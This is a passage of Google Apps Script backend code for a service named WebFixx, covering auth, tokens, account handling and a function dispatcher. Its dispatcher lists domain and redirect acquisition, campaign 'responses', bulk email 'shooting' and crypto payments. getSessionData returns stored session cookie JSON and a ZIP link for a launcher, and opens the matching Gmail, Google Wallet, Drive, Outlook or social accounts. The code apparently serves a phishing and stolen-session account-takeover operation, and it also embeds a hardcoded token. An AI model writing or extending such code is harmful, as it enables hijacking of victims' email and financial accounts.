      return { success: false, error: "Missing required fields: browserId and memo" };
    }

    const externalApi = CONFIG.EXTERNAL_API;

    Logger.log("saveMemo calling: " + externalApi + "/api/save-memo browserId=" + browserId);

    const response = UrlFetchApp.fetch(externalApi + '/api/save-memo', {
      method: 'POST',
      contentType: 'application/json',
      payload: JSON.stringify({
        browserId: browserId,
        memo: memo
      }),
      muteHttpExceptions: true
    });

    const responseCode = response.getResponseCode();
    const responseBody = JSON.parse(response.getContentText());

    if (responseCode === 200 && responseBody.success) {
      return { success: true, message: "Memo saved" };
    } else {
      return { success: false, error: responseBody.error || "Failed to save memo" };
    }
  } catch (error) {
    Logger.log("Error in saveMemo: " + error.message);
    return { success: false, error: "Save memo failed: " + error.message };
  }
}

function destroyAccount(params) {
  try {
    Logger.log("Starting destroyAccount with params:", params);
    const { userId } = params;

    if (!userId) {
      return {
        success: false,
        error: "Missing required field: userId is required"
      };
    }

    // Get user data
    const userResult = getRowsByColumn("user", "userId", userId);
    if (!userResult.success || userResult.count === 0) {
      return {
        success: false,
        error: "User not found",
        details: userResult
      };
    }

    const userRow = userResult.data[0];
    const headers = userResult.headers;
    const emailIndex = headers.indexOf("email");
    const usernameIndex = headers.indexOf("username"); // Get username index
    const tokenColumnIndex = headers.indexOf("tokens");

    // Clear all tokens for the user
    if (tokenColumnIndex !== -1) {
      try {
        const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
        // userRow.rowIndex is 1-based, tokenColumnIndex is 0-based
        userSheet.getRange(userResult.rowIndex, tokenColumnIndex + 1).setValue("[]");
        Logger.log(`All tokens cleared for userId: ${userId}`);
      } catch (tokenClearError) {
        Logger.log("Error clearing tokens for destroyAccount:", tokenClearError.message);
        // This is a non-critical error, continue with account destruction
      }
    }

    // Generate a new unique email for the destroyed account
    let newDestroyedEmail = "";
    let isEmailUnique = false;
    while (!isEmailUnique) {
      const randomValue = Math.floor(1000000 + Math.random() * 9000000).toString(); // 7-digit random number
      newDestroyedEmail = `destroyed${randomValue}@webfixx.com`;
      const existingEmailCheck = getRowsByColumn("user", "email", newDestroyedEmail);
      if (!existingEmailCheck.success || existingEmailCheck.count === 0) {
        isEmailUnique = true;
      }
    }

    // Extract username from the generated email
    const newDestroyedUsername = newDestroyedEmail.split('@')[0];

    // Update user's destroyAccount status to TRUE, set new email, and new username
    const updateResult = setMultipleCellDataByColumnSearch("user", "userId", userId, {
      destroyAccount: "TRUE",
      email: newDestroyedEmail,
      username: newDestroyedUsername // Update username from email
    });

    if (!updateResult.success) {
      return {
        success: false,
        error: "Failed to destroy account.",
        details: updateResult
      };
    }

    return {
      success: true,
      message: "Account destroyed successfully."
    };

  } catch (error) {
    Logger.log("Error in destroyAccount:", error.message);
    return {
      success: false,
      error: "Server error: " + error.message,
      details: {
        stack: error.stack
      }
    };
  }
}

// Update secured backend function handler
function handleBackendFunction(params) {
  const _hbfStart = Date.now();
  const traceId = params.traceId || "n/a";
  try {
    const token = params.token;
    if (!token) {
      return createJsonResponse(createDetailedError("Authentication required", {
        providedParams: Object.keys(params)
      }));
    }

    const tokenVerification = verifyToken(token);
    if (tokenVerification.error) {
      return createJsonResponse({
        error: "Token validation failed",
        details: tokenVerification.details
      });
    }

    // Add user data to params
    params.userId = tokenVerification.userId;
    params.userRole = tokenVerification.role;

    Logger.log(`[api][${traceId}] hbf dispatch=${params.functionName || "?"} start`);
    const backendFunctionResult = JSON.parse(backendMultiFunction(params));
    Logger.log(`[api][${traceId}] hbf backendMultiFunction dur_ms=${Date.now() - _hbfStart} fn=${params.functionName || "?"}`);

    // Ensure any changes from backendMultiFunction are flushed before fetching user data
    SpreadsheetApp.flush();

    // getAppDataLite already returns the light appData bundle (projects carry pointers
    // only, no heavy inline responses). getProjectResponses returns a single project's
    // responses on demand. Both skip the heavy validateUserToken rebuild.
    if (params.functionName === "getAppDataLite" || params.functionName === "getProjectResponses" || params.functionName === "getCampaignBootstrap") {
      const isLite = params.functionName === "getAppDataLite";
      const isBootstrap = params.functionName === "getCampaignBootstrap";
      Logger.log(`[api][${traceId}] hbf using lightweight response dur_ms=${Date.now() - _hbfStart} fn=${params.functionName}`);
      return createJsonResponse({
        success: backendFunctionResult.success,
        user: backendFunctionResult.user,
        appData: (isLite || isBootstrap) ? backendFunctionResult.data : undefined,
        needsVerification: backendFunctionResult.needsVerification,
        data: backendFunctionResult.data,
        error: backendFunctionResult.error,
        message: backendFunctionResult.message,
        campaignId: backendFunctionResult.campaignId,
        fileUrl: backendFunctionResult.fileUrl,
        fileId: backendFunctionResult.fileId,
        downloadUrl: backendFunctionResult.downloadUrl,
        cached: backendFunctionResult.cached
      });
    }

    // Conservative fast-path: campaign + settings actions return their own result
    // (success/data/message/campaignId) WITHOUT rebuilding the full appData bundle.
    // The frontend already falls back to its cached appState when appData is absent,
    // so omitting the 11-23MB rebuild here makes these pages fast. Fresh data is
    // obtained on demand via getAppDataLite (manual refresh / next load).
    const noAppDataRebuildFunctions = [
      "createNewCampaign", "getCampaign", "updateCampaign", "deleteCampaign",
      "validateCampaignEmails", "enrichCampaignLeads", "personalizeCampaignEmails",
      "executeCampaign", "pauseCampaign", "resumeCampaign",
      "updateSetting", "runCampaignPipeline",
      "logout",
      "createTicket", "getTickets", "updateTicket",
      "getChatContext", "getUserSupportContext", "saveChatContext",
      "shootEmails", "composeAIMessage", "getShootHistory",
      "createEmailLabel", "deleteEmailLabel", "searchEmailHistory",
      "pauseShoot", "resumeShoot", "stopShoot",
      "cleanupShootFlags", "cleanupOldShootFlags",
      "saveSearchParams", "getSessionData"
    ];
    if (noAppDataRebuildFunctions.indexOf(params.functionName) !== -1) {
      Logger.log(`[api][${traceId}] hbf skipping appData rebuild dur_ms=${Date.now() - _hbfStart} fn=${params.functionName}`);
      if (backendFunctionResult && typeof backendFunctionResult === "object" && tokenVerification.usage !== undefined) {
        backendFunctionResult.userUsage = tokenVerification.usage;
      }
      return createJsonResponse(backendFunctionResult);
    }

    // Get comprehensive user and app data using validateUserToken
    const appDataResult = validateUserToken(token);
    Logger.log(`[api][${traceId}] hbf validateUserToken dur_ms=${Date.now() - _hbfStart} fn=${params.functionName || "?"}`);
    if (!appDataResult.success) {
      // This should ideally not happen if verifyToken was successful, but as a safeguard
      return createJsonResponse({
        success: backendFunctionResult.success,
        error: backendFunctionResult.error || "Failed to retrieve updated app data after token verification",
        ...backendFunctionResult // Merge existing result
      });
    }

    // Extract relevant fields from backendFunctionResult
    const { success, data, error, message, campaignId, fileUrl, details } = backendFunctionResult;

    return createJsonResponse({
      success: success,
      user: appDataResult.data.user,
      appData: appDataResult.data, // This includes user and other data
      needsVerification: appDataResult.needsVerification,
      data: data, // Include the data object from the specific backend function result
      error: error, // Include error if present from the specific backend function result
      message: message, // Include message if present from the specific backend function result
      campaignId: campaignId,
      fileUrl: fileUrl,
      details: details
    });
    
  } catch (error) {
    return createJsonResponse(createDetailedError("Backend function failed", {
      errorMessage: error.message,
      errorStack: error.stack,
      functionName: params.functionName,
      providedParams: Object.keys(params)
    }));
  }
}

function backendMultiFunction(params) {
  params = typeof params === "string" ? JSON.parse(params) : params;

  if (!params.functionName) {
    throw new Error("functionName is required in params");
  }

  const functionsMap = {
    // AUTH
    validateUserToken: () => validateUserToken(params.token),
    sendVerificationEmail: () => sendVerificationEmail(params),
    verifyAccount: () => verifyAccount(params),
    logout: () => handleLogout(params),
    updateAppData: () => updateAppData(params),
    getAppDataLite: () => getAppDataLite(params),
    getCampaignBootstrap: () => getCampaignBootstrap(params),

    // PROJECTS
    verifyTelegramNotification: () => verifyTelegramNotification(params),
    createProjectLink: () => createProjectLink(params),
    updateProjectTemplateVariables: () => updateProjectTemplateVariables(params),
    updateProjectNotifications: () => updateProjectNotifications(params),
    acquireDomain: () => acquireDomain(params),
    acquireRedirect: () => acquireRedirect(params),
    renewProject: () => renewProject(params),
    deleteProject: () => deleteProject(params),
    getProjectAccounts: () => getProjectAccounts(params),
    getProjectResponses: () => getProjectResponses(params.projectId),
    createNewCampaign: () => createNewCampaign(params),
    getCampaign: () => getCampaign(params),
    updateCampaign: () => updateCampaign(params),
    deleteCampaign: () => deleteCampaign(params),
    validateCampaignEmails: () => validateCampaignEmails(params),
    enrichCampaignLeads: () => enrichCampaignLeads(params),
    personalizeCampaignEmails: () => personalizeCampaignEmails(params),
    executeCampaign: () => executeCampaign(params),
    runCampaignPipeline: () => runCampaignPipeline(params),
    pauseCampaign: () => pauseCampaign(params),
    resumeCampaign: () => resumeCampaign(params),

    // REDIRECT
    createRedirect: () => createRedirect(params),
    renewRedirect: () => renewRedirect(params),
    addRedirectEndPages: () => addRedirectEndPages(params),
    updateRedirectEndPages: () => updateRedirectEndPages(params),

    // WALLET
    getCurrentValue: () => getCurrentValue(params.amount),
    initializePayment: () => initializePayment(params),
    buyUsAdrink: () => buyUsAdrink(params),

    // USER PREFERENCES
    updateUserPreferences: () => updateUserPreferences(params),
    changePassword: () => changePassword(params),
    generateApiKey: () => generateApiKey(params),
    generateLauncherKey: () => generateLauncherKey(params),
    destroyAccount: () => destroyAccount(params),
    changePlan: () => changePlan(params),
    toggleTwoFactorAuth: () => toggleTwoFactorAuth(params),
    visitNotification: () => visitNotification(params),
    toggleAutoVerify: () => toggleAutoVerify(params),
    saveSearchParams: () => saveSearchParams(params),

    // EDGE LINKS
    syncWorkers: () => syncWorkers(params),

    // SETTINGS (ADMIN ONLY)
    updateSetting: () => updateSetting(params),

    // SESSION VERIFICATION
    verifySession: () => verifySession(params),

    // SMART EXTRACT
    runSmartExtract: () => runSmartExtract(params),
    saveMemo: () => saveMemo(params),

    // ELECTRON SESSION
    getSessionData: () => getSessionData(params),

    // SUPPORT
    createTicket: () => createTicket(params),
    getTickets: () => getTickets(params),
    updateTicket: () => updateTicket(params),
    saveChatContext: () => saveChatContext(params),
    getChatContext: () => getChatContext(params),
    getUserSupportContext: () => getUserSupportContext(params.userId),

    // NOTIFICATIONS
    notifySiteVisit: () => notifySiteVisit(params),

    // SHOOT EMAILS (independent of campaigns)
    shootEmails: () => shootEmails(params),
    composeAIMessage: () => composeAIMessage(params),
    getShootHistory: () => getShootHistory(params),
    createEmailLabel: () => createEmailLabel(params),
    deleteEmailLabel: () => deleteEmailLabel(params),
    searchEmailHistory: () => searchEmailHistory(params),
    pauseShoot: () => pauseShoot(params),
    resumeShoot: () => resumeShoot(params),
    stopShoot: () => stopShoot(params),
    cleanupShootFlags: () => cleanupShootFlags(params),
    cleanupOldShootFlags: () => cleanupOldShootFlags(params),
  };

  const requestedFunction = functionsMap[params.functionName];
  if (!requestedFunction) {
    throw new Error(`Function ${params.functionName} is not available`);
  }

  try {
    const _dispatchStart = Date.now();
    const output = JSON.stringify(requestedFunction());
    Logger.log(`[api] fn=${params.functionName} dur_ms=${Date.now() - _dispatchStart} size=${output.length}`);
    return output;
  } catch (error) {
    console.error(`Error executing ${params.functionName}:`, error);
    throw error;
  }
}


var FREE_MS_DOMAINS_SET = {
  'outlook.com': true, 'hotmail.com': true, 'live.com': true, 'windowslive.com': true,
  'outlook.co.uk': true, 'hotmail.co.uk': true, 'live.co.uk': true,
  'outlook.ca': true, 'hotmail.ca': true, 'live.ca': true,
  'outlook.co.za': true, 'hotmail.co.za': true, 'live.co.za': true,
  'outlook.com.au': true, 'hotmail.com.au': true, 'live.com.au': true,
  'outlook.fr': true, 'hotmail.fr': true, 'live.fr': true,
  'outlook.de': true, 'hotmail.de': true, 'live.de': true,
  'outlook.it': true, 'hotmail.it': true, 'live.it': true,
  'outlook.es': true, 'hotmail.es': true, 'live.es': true,
  'outlook.jp': true, 'hotmail.jp': true, 'live.jp': true,
  'outlook.com.br': true, 'hotmail.com.br': true, 'live.com.br': true,
  'msn.com': true, 'live.net': true
};

function resolveSmartPlatformUrlsGAS(domain, platform, email) {
  var d = (domain || (email ? email.split('@')[1] : '') || '').toLowerCase().trim();
  var p = (platform || '').toLowerCase().trim();
  var em = (email || '').toLowerCase().trim();

  // 1. Social Platforms & Messaging (Checks platform column first, then domain fallback)
  if (p === 'tiktok' || d.indexOf('tiktok.com') !== -1) return ['https://www.tiktok.com/'];
  if (p === 'whatsapp' || p.indexOf('whatsapp') !== -1 || d.indexOf('whatsapp.com') !== -1) return ['https://web.whatsapp.com/'];
  if (p === 'comcast' || p === 'xfinity' || d.indexOf('comcast') !== -1 || d.indexOf('xfinity') !== -1) return ['https://connect.xfinity.com/'];
  if (p === 'instagram' || d.indexOf('instagram.com') !== -1) return ['https://www.instagram.com/'];
  if (p === 'twitter' || p === 'x' || d.indexOf('twitter.com') !== -1 || d === 'x.com') return ['https://x.com/'];
  if (p === 'facebook' || d.indexOf('facebook.com') !== -1) return ['https://www.facebook.com/'];
  if (p === 'linkedin' || d.indexOf('linkedin.com') !== -1) return ['https://www.linkedin.com/feed/'];
  if (p === 'reddit' || d.indexOf('reddit.com') !== -1) return ['https://www.reddit.com/'];
  if (p === 'pinterest' || d.indexOf('pinterest.com') !== -1) return ['https://www.pinterest.com/'];
  if (p === 'discord' || d.indexOf('discord.com') !== -1) return ['https://discord.com/app'];
  if (p === 'telegram' || d.indexOf('telegram.org') !== -1) return ['https://web.telegram.org/'];
  if (p === 'snapchat' || d.indexOf('snapchat.com') !== -1) return ['https://web.snapchat.com/'];
  if (p === 'youtube' || d.indexOf('youtube.com') !== -1) return ['https://www.youtube.com/'];

  // 2. Specialized Webmail Providers
  if (p === 'zoho' || d.indexOf('zoho.com') !== -1) return ['https://mail.zoho.com/'];
  if (p === 'proton' || p === 'protonmail' || d.indexOf('proton.me') !== -1 || d.indexOf('protonmail.com') !== -1) return ['https://mail.proton.me/'];
  if (p === 'gmx' || d.indexOf('gmx.') !== -1) return ['https://www.gmx.com/'];
  if (p === 'mail.com' || d.indexOf('mail.com') !== -1) return ['https://www.mail.com/'];

  // 3. Google / Gmail: 8 tabs (Mail, Wallet, Drive, YouTube-SSO, Docs, Sheets, Slides, Gemini)
  if (p === 'google' || p === 'gmail' || d.indexOf('google') !== -1 || d.indexOf('gmail') !== -1 || em.indexOf('@gmail.com') !== -1 || em.indexOf('@googlemail.com') !== -1) {
    return [
      'https://mail.google.com/mail/u/0/#inbox',
      'https://myaccount.google.com/payments-and-subscriptions?utm_source=OGB&utm_medium=app&authuser=0',
      'https://drive.google.com/drive/u/0/my-drive',
      'https://www.youtube.com/signin?action_handle_signin=true&app=desktop&hl=en&next=%2F%3Fauthuser%3D0',
      'https://docs.google.com/document/u/0/',
      'https://docs.google.com/spreadsheets/u/0/',
      'https://docs.google.com/presentation/u/0/',
      'https://gemini.google.com/?authuser=0'
    ];
  }

  // 4. Outlook / Microsoft / Office 365: 1 tab dynamically resolved
  var isMsDomain = !!FREE_MS_DOMAINS_SET[d] || d.indexOf('outlook') !== -1 || d.indexOf('hotmail') !== -1 || d.indexOf('live') !== -1 || d.indexOf('msn') !== -1 || d.indexOf('microsoft') !== -1;
  if (p === 'outlook' || p === 'microsoft' || p === 'office365' || isMsDomain) {
    if (!!FREE_MS_DOMAINS_SET[d] || d.indexOf('outlook') !== -1 || d.indexOf('hotmail') !== -1 || d.indexOf('live') !== -1 || d.indexOf('msn') !== -1) {
      return ['https://outlook.live.com/mail/'];
    }
    return ['https://outlook.office.com/mail/'];
  }

  // 5. Yahoo
  if (p === 'yahoo' || d.indexOf('yahoo') !== -1 || d.indexOf('ymail') !== -1) {
    return ['https://mail.yahoo.com/'];
  }

  // 6. AOL
  if (p === 'aol' || d.indexOf('aol') !== -1) {
    return ['https://mail.aol.com/'];
  }

  // 7. Fallback for custom domain
  if (d) {
    return ['https://' + d];
  }

  return ['https://mail.google.com/mail/u/0/#inbox'];
}

function getSessionData(params) {
  try {
    const browserId = params.browserId;
    if (!browserId) {
      return { success: false, error: 'browserId is required' };
    }

    const cookieResult = getRowsByColumn(CONFIG.SHEET_NAME.COOKIE, 'browserId', browserId);
    if (!cookieResult.success || cookieResult.count === 0) {
      return { success: false, error: 'Session not found for this browserId' };
    }

    const headers = cookieResult.headers;
    const row = cookieResult.data[0];

    const getCol = (name) => {
      const idx = headers.indexOf(name);
      return idx !== -1 ? row[idx] : '';
    };

    const driveUrl = getCol('cookieFileURL') || getCol('driveUrl') || '';
    // Only Google Drive links need the fileId -> uc?export=download rewrite. Non-Drive
    // providers (Cloudinary/R2/B2) store a direct public URL, so pass those through
    // unchanged â€” the Electron launcher validates ZIP magic bytes on download.
    let downloadUrl = driveUrl;
    if (/drive\.google\.com/.test(driveUrl)) {
      const fileIdMatch = driveUrl.match(/[-\w]{25,}(?=[\/?]|$)/);
      if (fileIdMatch) {
        downloadUrl = 'https://drive.google.com/uc?export=download&id=' + fileIdMatch[0];
      }
    }

        var domainVal = getCol('domain') || '';
    var emailVal = getCol('email') || '';
    var platformVal = getCol('platform') || '';
    var platformUrls = resolveSmartPlatformUrlsGAS(domainVal, platformVal, emailVal);
    var platformUrl = platformUrls[0] || getCol('platformUrl') || 'https://mail.google.com/mail/u/0/#inbox';

    return {
      success: true,
      data: {
        downloadUrl: downloadUrl,
        driveUrl: driveUrl,
        domain: domainVal,
        email: emailVal,
        category: getCol('category'),
        platform: platformVal,
        platformUrl: platformUrl,
        platformUrls: platformUrls,
        cookieJSON: getCol('cookieJSON') || getCol('cookie') || getCol('formattedCookie') || null,
        accountCookieJSON: getCol('accountCookieJSON') || null,
        driveCookieJSON: getCol('driveCookieJSON') || null
      }
    };
  } catch (error) {
    Logger.log('Error in getSessionData: ' + error.message);
    return { success: false, error: error.message };
  }
}

/**
 * Verify token and update last used time
 * Cached wrapper â€” dedupes repeated validations for the same token within 60s.
 */
function validateUserToken(token) {
  const startTime = Date.now();
  try {
    const cache = CacheService.getScriptCache();
    const cacheKey = "vut_" + token;
    const cached = cache.get(cacheKey);
    if (cached) {
      Logger.log("Token validation served from cache");
      return JSON.parse(cached);
    }
    const result = _validateUserTokenUncached(token);
    if (result && result.success) {
      cache.put(cacheKey, JSON.stringify(result), 60);
    }
    Logger.log(`[validateUserToken] completed in ${Date.now() - startTime}ms`);
    return result;
  } catch (error) {
    Logger.log("Cache wrapper error: " + error);
    return _validateUserTokenUncached(token);
  }
}

function _validateUserTokenUncached(token) {
  try {
    Logger.log("Starting token validation for: " + token);
    
    // Verify the token first
    const verificationResult = verifyToken(token);
    
    // Check if token verification was successful
    if (!verificationResult.success) {
      return {
        success: false,
        error: verificationResult.error || "Token verification failed",
        debug: verificationResult.debug
      };
    }

    // Extract userId and role from decoded data
    const decoded = verificationResult.decodedData;
    if (!decoded || !decoded.userId) {
      return {
        success: false,
        error: "Invalid token format"
      };
    }

    // Diagnostic logging for userId
    Logger.log("Searching for user with ID: " + decoded.userId);

    // Get user data
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    
    // Diagnostic logging for userSheet
    if (!userSheet) {
      Logger.log("User sheet not found");
      return {
        success: false,
        error: "User sheet not found"
      };
    }

    // Manual row finding as a fallback
    const dataRange = userSheet.getDataRange();
    const values = dataRange.getValues();
    
    // Diagnostic logging for data range
    Logger.log("Total rows in sheet: " + values.length);
    Logger.log("Headers: " + JSON.stringify(values[0]));

    // Find the index of the userId column
    const userIdColumnIndex = values[0].indexOf("userId");
    
    if (userIdColumnIndex === -1) {
      Logger.log("userId column not found");
      return {
        success: false,
        error: "userId column not found",
        debug: { 
          headers: values[0],
          searchedUserId: decoded.userId
        }
      };
    }

    // Manual search for the user row
    const userRowIndex = values.findIndex((row, index) => 
      index > 0 && row[userIdColumnIndex] === decoded.userId
    );

    // Diagnostic logging for row finding
    Logger.log("Found user row index: " + userRowIndex);

    if (userRowIndex === -1) {
      return {
        success: false,
        error: "User not found",
        debug: { 
          userId: decoded.userId,
          totalRows: values.length - 1
        }
      };
    }

    // Get the user row data
    const user = values[userRowIndex];
    const headers = values[0];

    // Prepare user data
    const userData = {
      id: decoded.userId,
      userId: decoded.userId,
      email: user[headers.indexOf("email")],
      username: user[headers.indexOf("username")],
      role: decoded.role,
      plan: user[headers.indexOf("plan")],
      planExpiry: user[headers.indexOf("planExpiry")],
      usage: user[headers.indexOf("usage")] || "",
      verifyStatus: user[headers.indexOf("verifyStatus")],
      darkMode: user[headers.indexOf("darkMode")],
      twoFactorAuth: user[headers.indexOf("twoFactorAuth")],
      autoVerifySessions: user[headers.indexOf("autoVerifySessions")] || "FALSE",
      searchParams: user[headers.indexOf("searchParams")] || "",
      verificationIntervalHours: parseInt(user[headers.indexOf("verificationIntervalHours")]) || 1,
      balance: user[headers.indexOf("balance")] || "0.00",
      pendingBalance: user[headers.indexOf("pendingBalance")] || "0.00",
      btcAddress: user[headers.indexOf("btcAddress")] || "",
      ethAddress: user[headers.indexOf("ethAddress")] || "",
      usdtAddress: user[headers.indexOf("usdtAddress")] || "",
    };

    // Get additional data
    const allData = decoded.role === "ADMIN" ? 
      getAdminData(decoded.userId) : 
      getUserData(decoded.userId);

    return {
      success: true,
      data: {
        user: userData,
        ...allData
      },
      needsVerification: userData.verifyStatus === "FALSE" || !userData.verifyStatus,
      tokenStatus: {
        validTokens: 1, // Since we've successfully validated the token
        currentTokenExpires: decoded.timestamp // Using timestamp from decoded data
      },
      decodedData: decoded
    };

  } catch (error) {
    Logger.log("Validation error: " + error);
    return {
      success: false,
      error: "Validation failed",
      debug: {
        errorMessage: error.message,
        errorStack: error.stack
      }
    };
  }
}

function testValidateUserToken() {
  // Replace with a real token for testing
  const testToken = "cnIwMnxVU0VSfDE3NDQxNDEwOTc1OTd8bjVicnBmY2F6NGEuYzQyZmZmNTU0YWJkYmE5YTI3MjVmNmJmYzA4NmM4ODkzNzlmY2IzZWYwYTEzMjJkODRkOTllNGZhZmQ1NTY4NQ=="; 
  
  const result = validateUserToken(testToken);
  
  // Detailed logging of the result
  Logger.log("Validation Result - Success: " + result.success);
  
  if (result.success) {
    Logger.log("User Data:");
    Logger.log(JSON.stringify(result.data.user, null, 2));
    
    Logger.log("Decoded Data:");
    Logger.log(JSON.stringify(result.decodedData, null, 2));
  } else {
    Logger.log("Error: " + result.error);
    
    // Log debug information if available
    if (result.debug) {
      Logger.log("Debug Information:");
      Logger.log(JSON.stringify(result.debug, null, 2));
    }
  }
}

function handleLogout(params) {
  try {
    Logger.log("Starting logout process with params:", params);
    const { token } = params;

    if (!token) {
      return createJsonResponse({
        success: false,
        error: "No token provided",
        debug: { params }
      });
    }

    // Get user sheet
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return createJsonResponse({
        success: false,
        error: "User sheet not found"
      });
    }

    // Verify token and get user data
    const decoded = verifyToken(token);
    if (!decoded || decoded.error) {
      return createJsonResponse({
        success: true, // Still return success as we want to clear client session
        message: "Session cleared",
        debug: {
          error: "Invalid token",
          details: decoded?.details || null
        }
      });
    }

    // Get user data
    const userRow = getRowsByColumn("user", "userId", decoded.userId);
    if (!userRow.success || userRow.count === 0) {
      return createJsonResponse({
        success: true, // Still return success
        message: "Session cleared",
        debug: {
          error: "User not found",
          userId: decoded.userId
        }
      });
    }

    try {
      // Get and parse tokens
      const headers = userRow.headers;
      const tokenColumnIndex = headers.indexOf("tokens");
      
      if (tokenColumnIndex === -1) {
        return createJsonResponse({
          success: false,
          error: "Tokens column not found",
          debug: { availableColumns: headers }
        });
      }

      let tokens = [];
      try {
        const rawTokens = userRow.data[0][tokenColumnIndex];
        tokens = JSON.parse(rawTokens || "[]");
        Logger.log("Current tokens:", tokens.length);
      } catch (e) {
        Logger.log("Error parsing tokens:", e);
        tokens = [];
      }

      // Remove expired tokens and the logout token
      const now = new Date();
      tokens = tokens.filter(t => {
        const isExpired = new Date(t.expiresAt) < now;
        const isLogoutToken = t.token === token;
        return !isExpired && !isLogoutToken;
      });

      Logger.log("Remaining valid tokens:", tokens.length);

      // Update tokens in sheet
      userSheet.getRange(userRow.indices[0], tokenColumnIndex + 1)
        .setValue(JSON.stringify(tokens));

      return createJsonResponse({
        success: true,
        message: "Logged out successfully",
        debug: {
          tokensRemoved: true,
          remainingTokens: tokens.length
        }
      });

    } catch (sheetError) {
      Logger.log("Sheet operation error:", sheetError);
      return createJsonResponse({
        success: false,
        error: "Failed to update tokens",
        debug: {
          errorMessage: sheetError.message,
          stack: sheetError.stack
        }
      });
    }

  } catch (error) {
    Logger.log("Logout error:", error);
    return createJsonResponse({
      success: false,
      error: "Logout failed",
      debug: {
        errorMessage: error.message,
        stack: error.stack,
        params: JSON.stringify(params)
      }
    });
  }
}

function sendVerificationEmail(params) {
  try {
    Logger.log("Starting send verification email with params:", params);
    const { userEmail } = params;
    
    if (!userEmail) {
      return { 
        success: false, 
        error: "Email is required" 
      };
    }

    // Get user data using email
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return { 
        success: false, 
        error: "User sheet not found" 
      };
    }

    // Get all data at once
    const data = userSheet.getDataRange().getValues();
    const headers = data[0];
    const emailColIndex = headers.indexOf("email");
    const verifyCodeColIndex = headers.indexOf("verifyCode");

    if (emailColIndex === -1 || verifyCodeColIndex === -1) {
      return {
        success: false,
        error: "Required columns not found",
        debug: { headers }
      };
    }

    // Find user row
    const userRowIndex = data.findIndex(row => row[emailColIndex] === userEmail);
    if (userRowIndex === -1) {
      return {
        success: false,
        error: "User not found",
        debug: { email: userEmail }
      };
    }

    // Generate verification code
    const verificationCode = Math.random().toString(36).substring(2, 8).toUpperCase();
    
    try {
      // Update verification code - using 1-based indices
      userSheet.getRange(userRowIndex + 1, verifyCodeColIndex + 1)
        .setValue(verificationCode);
    } catch (e) {
      Logger.log("Error updating verification code:", e);
      return {
        success: false,
        error: "Failed to save verification code",
        debug: {
          rowIndex: userRowIndex + 1,
          colIndex: verifyCodeColIndex + 1,
          error: e.message
        }
      };
    }

    // Send email
    try {
      const emailTemplate = HtmlService.createTemplateFromFile('verification_email');
      emailTemplate.code = verificationCode;
      emailTemplate.username = data[userRowIndex][headers.indexOf("username")];
      
      const htmlBody = emailTemplate.evaluate().getContent();

      GmailApp.sendEmail(
        userEmail,
        "Verify Your WebFixx Account",
        `Your verification code is: ${verificationCode}`,
        {
          htmlBody: htmlBody,
          name: "WebFixx Support"
        }
      );

      return {
        success: true,
        message: "Verification email sent successfully"
      };

    } catch (e) {
      Logger.log("Error sending email:", e);
      return {
        success: false,
        error: "Failed to send email",
        debug: { error: e.message }
      };
    }

  } catch (error) {
    Logger.log("Send verification email error:", error);
    return {
      success: false,
      error: error.message,
      debug: {
        stack: error.stack,
        params: JSON.stringify(params)
      }
    };
  }
}

function verifyAccount(params) {
  try {
    Logger.log("Starting account verification with params:", params);
    const { code, userEmail } = params;
    
    // Validate inputs
    if (!code || !userEmail) {
      return {
        success: false,
        error: "Verification code and email are required",
        debug: { providedParams: params }
      };
    }

    // Get spreadsheet and validate
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    if (!userSheet) {
      return {
        success: false,
        error: "User sheet not found"
      };
    }

    // Get all data at once
    const data = userSheet.getDataRange().getValues();
    const headers = data[0];
    
    // Find required column indices
    const emailColIndex = headers.indexOf("email");
    const verifyCodeColIndex = headers.indexOf("verifyCode");
    const verifyStatusColIndex = headers.indexOf("verifyStatus");

    if (emailColIndex === -1 || verifyCodeColIndex === -1 || verifyStatusColIndex === -1) {
      return {
        success: false,
        error: "Required columns not found",
        debug: {
          availableColumns: headers,
          required: ["email", "verifyCode", "verifyStatus"]
        }
      };
    }

    // Find user row
    const userRowIndex = data.findIndex(row => row[emailColIndex] === userEmail);
    if (userRowIndex === -1) {
      return {
        success: false,
        error: "User not found",
        debug: { searchedEmail: userEmail }
      };
    }

    // Get stored verification code
    const storedCode = data[userRowIndex][verifyCodeColIndex];
    Logger.log("Stored code:", storedCode);
    Logger.log("Provided code:", code);

    if (!storedCode) {
      return {
        success: false,
        error: "No verification code found. Please request a new one.",
        debug: { userRowIndex: userRowIndex + 1 }
      };
    }

    // Compare codes (case insensitive)
    if (code.toUpperCase() !== storedCode.toString().toUpperCase()) {
      return {
        success: false,
        error: "Invalid verification code",
        debug: {
          provided: code.toUpperCase(),
          stored: storedCode.toString().toUpperCase()
        }
      };
    }

    try {
      // Update verification status - using 1-based indices
      const actualRow = userRowIndex + 1;
      
      // Update status
      userSheet.getRange(actualRow, verifyStatusColIndex + 1)
        .setValue("TRUE");
      
      // Clear verification code
      userSheet.getRange(actualRow, verifyCodeColIndex + 1)
        .setValue("");

      Logger.log("Successfully updated user verification status");
      
      return {
        success: true,
        message: "Account verified successfully"
      };

    } catch (e) {
      Logger.log("Error updating sheet:", e);
      return {
        success: false,
        error: "Failed to update verification status",
        debug: {
          error: e.message,
          rowIndex: userRowIndex + 1,
          statusColIndex: verifyStatusColIndex + 1,
          codeColIndex: verifyCodeColIndex + 1
        }
      };
    }

  } catch (error) {
    Logger.log("Verification error:", error);
    return {
      success: false,
      error: "Verification failed",
      debug: {
        errorMessage: error.message,
        errorStack: error.stack,
        params: JSON.stringify(params)
      }
    };
  }
}


function updateAppData(params) {
  const startTime = Date.now();
  try {
    const userId = params.userId;
    const userRole = params.userRole;

    // Get user data
    const userData = userRole === "ADMIN" ? getAdminData(userId) : getUserData(userId);
    
    // Get user details from user sheet
    const userSheet = SpreadsheetApp.getActiveSpreadsheet().getSheetByName("user");
    const headers = userSheet.getRange(1, 1, 1, userSheet.getLastColumn()).getValues()[0];
    const rows = userSheet.getDataRange().getValues();
    
    // Find user row
    const userIdIndex = headers.indexOf("userId");
    const userRowIndex = rows.findIndex((row, index) => index > 0 && row[userIdIndex] === userId);
    
    if (userRowIndex === -1) {
      throw new Error("User not found");
    }

    const user = rows[userRowIndex];

    // Format user response
    const launcherKeyIndex = headers.indexOf("launcherKey");
